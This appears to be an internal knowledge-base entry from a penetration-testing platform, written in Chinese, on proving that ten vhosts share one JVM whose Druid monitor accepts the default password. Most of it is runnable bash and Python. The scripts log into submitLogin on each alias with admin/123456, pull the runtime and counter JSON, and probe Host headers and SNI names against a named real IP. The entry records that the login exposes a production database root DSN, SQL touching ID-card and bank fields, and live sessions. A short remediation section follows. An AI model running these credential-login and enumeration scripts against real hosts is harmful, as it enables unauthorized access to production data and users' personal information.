# 多 vhost 共用同一 JVM + 同一 Druid 默认口令：暴露面 N 倍放大的确认方法

> 关系：**凭据怎么拿、登录后读什么**见 kb#29152（Druid submitLogin 默认口令 → DSN/SQL/URI/会话）。
> 本条只回答**另一个问题**：怎么证明「这一堆域名是同一个实例」而不是「一堆同构副本」，
> 以及怎么证明「这批别名就是全部入口」。
> 两者叠加才是「暴露面 N 倍放大」这个结论；单看 kb#29152 只能得出「一台机器上一个弱口令」。

---

## 1. 结论先行

一个 Spring Boot 部署 + 一个 Druid StatViewServlet，被 N 个业务 vhost（`www` / `www1..4` / `app` / `app1..4` 之类）
同时反向代理到同一后端的场景下，默认口令的暴露面不是 1 而是 N：

- **N 个独立公网入口**：改口令、下线监控台、封某个 IP/域名，都只能收敛 1/N；
- **N 份重复取证**：任一别名都能独立拿到同一份 DSN / SQL / URI / 活跃会话；
- **判死不了**：只要有一个别名漏加固，其余全部白改。

但要坐实这一点，必须过两道证明：**(A) 同实例**、**(B) 别名即全集**。

---

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 能直连目标 443；**必须** `curl -k --noproxy '*'`（走 mitm 会把 302 改成 200、丢 Set-Cookie ⇒ 假阴性） |
| 凭据 | 任一别名上 Druid 默认/常见口令已命中（见 kb#29152） |
| 别名清单 | 证书 SAN、DNS 命名规律、前端 bundle 里的 host 常量、同运营主体其他站点互链 |
| 口径 | 口令只做**默认/常见点验证**，单入口 ≤50 次 / ≤5 分钟，命中即停，不做字典强度验证 |

---

## 3. 证明 A：这些域名是同一个 JVM（而非多套同构副本）

### 3.1 为什么必须证明

同构副本（同一镜像部署多份）在**前端字节、HTTP 头、basic.json 的版本字段**上会完全一致 ——
这些都不足以区分「一个实例」和「十个实例」。唯一可靠的区分是**累计计数器**：
独立实例的 `RequestCount` / `JdbcExecuteCount` 不可能恰好同值。

### 3.2 命令

```bash
D=/prod-api/druid
for h in www www1 www2 www3 www4 app app1 app2 app3 app4; do
  H="https://$h.<domain>"
  # ① 一发默认口令，各自落独立 cookie jar
  curl -sk --noproxy '*' -c "jar_$h" -o "login_$h" -X POST "$H$D/submitLogin" \
       --data 'loginUsername=admin&loginPassword=123456'
  echo "== $h submitLogin: $(cat login_$h) ($(wc -c < login_$h)B)"
  # ② 运行时指纹：JavaClassPath / StartTime / JavaVersion
  curl -sk --noproxy '*' -b "jar_$h" "$H$D/basic.json" -o "basic_$h.json"
  # ③ 计数器 oracle：RequestCount / JdbcExecuteCount / SessionCount / ContextPath
  curl -sk --noproxy '*' -b "jar_$h" "$H$D/webapp.json" -o "webapp_$h.json"
done

# 归并比对
python3 - <<'PY'
import json,glob
rows=[]
for f in sorted(glob.glob('webapp_*.json')):
    h=f[7:-5]
    try: c=json.load(open(f))['Content'][0]
    except Exception as e: print(h,'ERR',e); continue
    b=json.load(open(f'basic_{h}.json'))['Content']
    rows.append((h,c.get('RequestCount'),c.get('JdbcExecuteCount'),
                 c.get('SessionCount'),c.get('ContextPath'),
                 b.get('JavaClassPath'),b.get('StartTime'),b.get('JavaVersion')))
for r in rows: print(r)
PY
```

### 3.3 判据（三条同时成立）

1. `basic.json` 的 `JavaClassPath` / `StartTime` / `JavaVersion` **逐字相同**
   （本例 `/opt/java/<app>/app/<app>.jar`、`2026-11-11 05:47:28`、`11.0.21`）。
2. `webapp.json` 的 `RequestCount` / `JdbcExecuteCount` **差值只有采样间隔那几笔**（本例差 2），
   且 `SessionCount`、`ContextPath` 相同。
3. 静态产物逐字节相同：`GET /` 的 `ETag` / `Last-Modified` / body md5 一致，主 JS bundle 的 md5 一致
   （辅助证据，单用不足以定性）。

> 反向判据：若某别名 `StartTime` 差几分钟、`RequestCount` 差一个数量级，
> 那它是**独立实例**，本条退化成「多个独立站点各自弱口令」，影响表述完全不同。

### 3.4 顺手能拿到的东西

- 计数器本身就暴露**业务体量**（本例单实例 37 万请求 / 42 万次 JDBC / 145 会话）；
- `datasource.json` 的 `LogicConnectCount` / `ExecuteCount` 十万级 ⇒ 证明是生产库，不是测试实例。

---

## 4. 证明 B：这批别名就是全部入口（边缘 Host 白名单反证）

### 4.1 目的

避免两个方向的错误：
- 漏掉一个别名 ⇒ 影响被低估；
- 把「GoEdge/Nginx 任意 Host 都回落到某站点」误当成「又发现一个入口」⇒ 假阳性。

### 4.2 命令

```bash
IP=<edge-ip>
# ① 随机不存在的 Host —— 期望 530 / 固定体积「域名未配置」
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Host: zzq9f3k.invalid' https://$IP/
# ② 直连 IP 或 Host: 127.0.0.1 —— GoEdge 常回 200 + 「Error 1003 请使用域名访问」，且任意路径同一页
curl -sk --noproxy '*' -D - -o /dev/null https://$IP/
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Host: 127.0.0.1' https://$IP/actuator
# ③ 管理/运维语义 Host 批量反证（admin/manage/jpom/goedge/ruoyi/system/console/monitor/backend/... 约 110 个）
#    期望全部 530/4154B —— 说明不存在隐藏后台，别名清单即全集
# ④ SNI 维度：证书是按 SNI 发的，换 SNI 就是换站点
for n in static static1 static2 static3 static4 apk apk1 apk2 apk3 apk4 test222; do
  printf '%-10s ' $n
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "https://$n.<domain>/"
done
# ⑤ 证书边界
echo | openssl s_client -connect $IP:443 -servername $IP 2>/dev/null | openssl x509 -noout -subject -dates
for h in www www1 app; do
  echo | openssl s_client -connect $IP:443 -servername "$h.<domain>" 2>/dev/null | openssl x509 -noout -subject -dates
done
```

### 4.3 判读

| 观察 | 含义 |
|---|---|
| 随机 Host → **530 + 「域名未配置」**（本例 4154B） | 边缘有 Host 白名单，非泛解析 ⇒ 别名清单可信 |
| Host=IP/127.0.0.1 → 200 + GoEdge **Error 1003**（本例 3798B，任意路径同页） | 这是兜底错误页，**不是入口**；别把它当成未授权访问 |
| 管理语义 Host 全 530 | 没有隐藏后台/异构部署 ⇒ 这 N 个别名就是唯一可用入口 |
| 部分 SNI 回 403/548B「403 forbidden」 | 有该 vhost 但被规则拒绝，不是业务入口 |
| 某 SNI 回 200 的宝塔默认空站点（本例 917B） | 是另一套无关部署，别混进来 |
| 仅单域名 LE 证书、无通配 | 无法用通配证书扩出未公开别名 |

---

## 5. 判据汇总（写报告直接照抄）

```
① N 个别名逐发默认口令 → 全部 200 / 7B "success" + 各自 JSESSIONID
② N 个别名的 basic.json JavaClassPath/StartTime/JavaVersion 逐字相同
③ N 个别名的 webapp.json RequestCount/JdbcExecuteCount 差值 = 采样间隔（本例差 2），SessionCount 相同
④ 随机 Host → 530「域名未配置」；Host=IP → GoEdge Error 1003 兜底页（负控成立）
⑤ 约 110 个管理语义 Host 全 530 ⇒ 别名即全集
⑥ 影响：同一 JVM 上有 N 个独立匿名管理入口，每个都能重复取得生产库 DSN / 全量 SQL / 全量 URI / 活跃会话
```

---

## 6. 失败原因（每条都实际踩过）

| 现象 | 根因 | 处理 |
|---|---|---|
| 某别名 `submitLogin` 回 5B `error`，其余 `success` | 该 vhost 单独改过口令，或打到的是另一套部署 | 先跑第 3.3 条的指纹比对，确认它是不是同一 JVM 再下结论 |
| 全部别名 302、拿不到 JSON | context path 猜错 | **从 302 的 Location 取真实 `/xxx/druid/`**，不要硬拼 `/druid/` |
| Set-Cookie 丢失 / 302 变 200 | 走了本地或平台代理 | `curl -sk --noproxy '*'` |
| 计数器全 0 / 字段缺失 | 打到了 SPA 兜底页（200 + HTML） | 看响应首字节是否为 `{"ResultCode":1,"Content":...}`，HTML 不算证据 |
| 「发现第 11 个入口」其实是通用兜底 | 该边缘对任意 Host 都回 200 | 必须先做第 4.2 ① 的随机 Host 负控 |
| `StartTime` 差几分钟但其余一致 | 真的独立实例（滚动发布/多副本） | 本条不成立，改写为「多实例各自弱口令」，暴露面按实例数算而不是域名数算 |

---

## 7. 影响与修复口径

- 修复不能只改一台/一个 vhost：**所有别名的 Druid 都要下线或改口令**，并在边缘层对 `/druid/*` 统一 deny。
- 评估时应把「入口数 × 每入口可取数据面」一起写：本例 N=10，单入口即可取
  `jdbc:mysql://localhost:33066/<db>` + `root`、全量 SQL（含 `user_certification` 的 phone/name/id_card/bank_no/zfb）、
  全量后端 URI、活跃会话。
- 若发现某别名未挂 Druid 但同 JVM 可达，仍算暴露面未收敛（同一 JVM 的其他路径仍可能泄露）。

---

## 8. 溯源

- finding_id=3988 / task#256，`finding_checks.verdict=verified`、`findings.status=confirmed`。
- 执行时间/工件：2026-11-13 14:16–14:35，执行机 `/root/artex/data/tasks/256/i143448`；
  `curl -sk --noproxy '*'` 直连 46.149.193.96（未走平台记录代理，故无 traffic_id，证据以命令原始回显为准）。
- 同族：kb#29152（Druid 默认口令本身的取法与可读数面）。